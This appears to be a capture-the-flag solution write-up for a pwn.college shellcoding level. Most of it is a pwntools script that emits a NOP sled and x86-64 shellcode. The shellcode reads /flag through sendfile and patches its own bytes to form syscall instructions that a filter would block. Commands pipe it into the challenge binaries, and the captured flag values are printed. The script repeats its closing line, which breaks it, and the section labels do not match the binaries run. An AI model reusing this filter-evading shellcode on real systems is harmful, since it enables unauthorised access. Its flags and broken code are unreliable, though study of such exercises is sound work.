## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

sys.stdout.buffer.write(b"\x90" * 4096 + asm("""
    movabs  rbx, 0x11111167616c662f
    shl     rbx, 0x18
    shr     rbx, 0x18
    push    rbx
    
    mov     rdx, 0x1111111111111104
    shl     rdx, 0x38
    shr     rdx, 0x30
    xor     rsi, rsi
    mov     rdi, rsp
    mov     rax, 0x1111111111111102
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x0000000001338052]
    sub     bx,  0xc47a
    mov     [0x0000000001338052], bx
    mov     ecx, ecx
    
    mov     r10, 0x11111111111103e8
    shl     r10, 0x30
    shr     r10, 0x30
    xor     rdx, rdx
    mov     rsi, rax
    mov     rdi, 0x1111111111111101
    shl     rdi, 0x38
    shr     rdi, 0x38
    mov     rax, 0x1111111111111128
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013380a5]
    sub     bx,  0xc47a
    mov     [0x00000000013380a5], bx
    mov     ecx, ecx
    
    xor     rdi, rdi
    mov     rax, 0x111111111111113c
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013380d1]
    sub     bx,  0xc47a
    mov     [0x00000000013380d1], bx
    mov     ecx, ecx    
""", arch="amd64", os="linux"))
""", arch="amd64", os="linux"))
```
```bash
python3 babyshell.py | /babyshell_level6_teaching1
# pwn_college{8c57b2087017c952366f25952a3fd790a52676cc}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py | /babyshell_level6_testing2
# pwn_college{697ad6cd4fa1f7c60a3e6d7671d24511347ca8bf}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py | /babyshell_level4_testing2
# pwn_college{e3fbf99bcb53408325904819b0cf9dbca63bca75}
```
</details>

## Reference
* https://null-byte.wonderhowto.com/how-to/writing-64-bit-shellcode-part-2-removing-null-bytes-0161591/